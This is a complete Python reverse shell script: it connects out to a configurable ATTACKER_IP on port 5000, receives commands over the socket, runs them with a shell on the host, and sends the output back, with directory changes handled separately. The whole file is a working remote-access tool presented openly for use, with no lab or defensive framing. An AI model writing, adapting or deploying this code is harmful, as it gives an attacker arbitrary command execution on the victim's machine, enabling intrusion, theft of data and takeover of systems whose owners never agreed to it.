import socket
import subprocess
import os

def connect_to_attacker():
    # Change Attacker ip
    ATTACKER_IP = '127.0.0.1' 
    PORT = 5000

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    
    try:
        print(f"[*] Attempting to connect to {ATTACKER_IP}:{PORT}")
        s.connect((ATTACKER_IP, PORT))
        print("[+] Connection established.")
        
        while True:
            command = s.recv(1024).decode('utf-8')
            
            if 'exit' in command.lower():
                break
            
            if command.startswith('cd '):
                try:
                    target_dir = command[3:].strip()
                    os.chdir(target_dir)
                    s.send(f"Changed directory to: {os.getcwd()}\n".encode())
                except FileNotFoundError:
                    s.send(b"Error: Directory not found\n")
                except Exception as e:
                    s.send(f"Error changing directory: {str(e)}\n".encode())
                continue
            
            proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
            output_bytes = proc.stdout.read() + proc.stderr.read()
            
            if not output_bytes:
                s.send(b"[Command executed with no output]\n")
            else:
                s.send(output_bytes)
                
    except ConnectionRefusedError:
        print("[-] Connection refused. Ensure the listener is active.")
    except Exception as e:
        print(f"[-] Error: {e}")
    finally:
        s.close()

if __name__ == "__main__":
    connect_to_attacker()